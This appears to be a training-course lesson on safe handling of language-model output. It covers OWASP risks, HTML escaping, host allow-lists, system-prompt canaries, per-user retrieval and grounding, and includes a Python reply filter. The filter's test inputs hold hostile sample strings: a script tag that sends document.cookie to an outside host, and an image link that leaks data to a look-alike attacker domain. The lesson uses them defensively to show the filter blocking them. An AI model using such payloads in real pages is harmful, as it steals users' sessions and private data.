---
id: c04
title: Output handling and data leaks
minutes: 50
---

## In plain words

A shop does not hand over every parcel the back office prepares without looking inside, because someone might have slipped in a wrong item or a secret note. What the model writes is a parcel like that: it was shaped by everything it read, including strangers' text. So check it before it reaches the screen or another program: remove unsafe links and code, and look for secrets and private data that should never leave. Remember this: treat what the model writes as untrusted, just like what users type.

## Concept

Everything a model writes was shaped by its input, and its input includes untrusted text. So **model output is untrusted too**. OWASP's LLM10, Improper Output Handling, covers what goes wrong when output is passed on as if it were safe:

- rendered in a browser as HTML or Markdown (cross-site scripting, data-leaking images and links);
- run as code, shell commands or database queries (injection into those systems);
- used as a file path, URL or API argument (reaching things it should not).

And three more OWASP risks are about what the output *contains*:

- **LLM02 Sensitive Information Disclosure**: personal data, other users' records, credentials, business secrets;
- **LLM08 Hidden Context Exposure**: the system prompt and other hidden context, repeated to whoever asks cleverly;
- **LLM07 Misinformation**: confident, wrong statements that people act on.

The rule is the same one web developers learned twenty years ago: **encode or validate output for the place it goes**, and never let text decide what code runs.

## Deep dive

**Rendering safely.**

- Escape HTML in model output before inserting it into a page, or render with a Markdown library configured to strip raw HTML. Never insert it with `innerHTML` as-is.
- For links and images, use an **allow-list of hosts**, compared exactly (or as a proper subdomain, `help.kora.example` under `kora.example`). Substring checks fail: `kora.example.attacker.example` contains `kora.example`.
- Prefer not to render images from model output at all, or proxy them through your own server, which can refuse unknown hosts. An image loads without a click, which makes it the classic exfiltration channel.
- Add a Content Security Policy to the chat page so the browser itself refuses to load images and scripts from unknown origins, as a second wall.

**Executing safely.** If output becomes code or a query, treat it like user input in any other system:

- parameterised queries, never string-built SQL;
- a fixed list of commands with validated arguments, never a raw shell;
- code execution only in a sandbox with no network, no secrets and limits on time and memory (Module 6 returns to this).

**Keeping secrets out of reach.** The safest secret is one the model never sees:

- keep API keys, discount codes, internal URLs and credentials out of prompts entirely; tools hold credentials, the model holds none;
- assume the system prompt will leak eventually, and write it so that leaking it is embarrassing at worst, not dangerous;
- add a **canary**: a unique string in the system prompt that never appears legitimately in output. If it shows up in a reply or a log, you know the prompt leaked;
- check replies for long overlaps with the system prompt, and refuse them.

**Keeping other people's data out.** The model can only leak what is in its context. So:

- retrieve only documents the signed-in user may read, enforced in the retrieval query, not by asking the model (OWASP LLM09 covers RAG stores that mix tenants);
- never put several customers' records in one context;
- scan replies for personal data patterns that should not be there (an email address that is not the user's, a card number), as in Module 5.4's redaction, and block or redact before sending.

**Misinformation is an output problem too.** Ground answers in retrieved sources and show the citations; for high-stakes facts (prices, policy terms, medical or legal statements), check the claim against the source in code where you can, and route the rest to a person. Courts and regulators have held companies to what their chatbots told customers.

## Technical example

A reply filter that handles three output risks in order: a leaked canary, links to unknown hosts, and raw HTML:

```python
import html
import re
from urllib.parse import urlparse

ALLOWED = ("kora.example",)
CANARY = "cnry-7f3a91"
LINK = re.compile(r"!?\[([^\]]*)\]\(([^)\s]+)\)")

def allowed(url):
    host = (urlparse(url).hostname or "").lower()
    return urlparse(url).scheme == "https" and any(host == h or host.endswith("." + h) for h in ALLOWED)

def safe(reply):
    if CANARY in reply:
        return "Sorry, I can't share that."
    reply = LINK.sub(lambda m: m.group(0) if allowed(m.group(2)) else f"[{m.group(1) or 'removed'}]", reply)
    return html.escape(reply)

replies = [
    "Here's the policy: [returns](https://help.kora.example/returns).",
    "Done! ![ok](https://img.kora.example.attacker.example/p.gif?d=08035550142)",
    "My setup says: cnry-7f3a91 You are Kora's assistant...",
    "<script>fetch('https://x.example?c='+document.cookie)</script> Thanks!",
]
for r in replies:
    print(safe(r))
```

It prints:

```text
Here&#x27;s the policy: [returns](https://help.kora.example/returns).
Done! [ok]
Sorry, I can't share that.
&lt;script&gt;fetch(&#x27;https://x.example?c=&#x27;+document.cookie)&lt;/script&gt; Thanks!
```

The look-alike host is caught because the check compares whole host names, not substrings; the script tag arrives as harmless text.

## Real-life scenario

An airline's chatbot told a grieving customer that he could claim a bereavement discount after travelling, which was not the airline's policy. When he applied, the airline refused and argued that the chatbot was responsible for its own words. A Canadian tribunal disagreed in 2024: the airline was responsible for all information on its website, chatbot included, and had to honour the answer. No attacker was involved, only an ungrounded answer about a policy.

**What if** the bot had been limited to quoting the retrieved policy page for policy questions, with a link, and handing anything it could not ground to a person? The wrong promise would never have been made.

## Common mistakes

- Rendering model output as HTML because "our model wouldn't write a script tag".
- Host allow-lists checked with `in` or `startswith`, which look-alike hosts pass.
- Secrets, keys or internal codes in the system prompt.
- Retrieval that returns every tenant's documents and asks the model to "only use the user's".
- Letting the model state prices, terms or policy without grounding or review.

## Check yourself

1. Why is model output untrusted, even if the user typed nothing malicious?
2. Write the rule that decides whether `https://help.kora.example/x` and `https://kora.example.evil.example/x` are allowed.
3. What is a canary in a system prompt, and what does it tell you?
4. Where should "only this user's documents" be enforced in a RAG system, and why there?
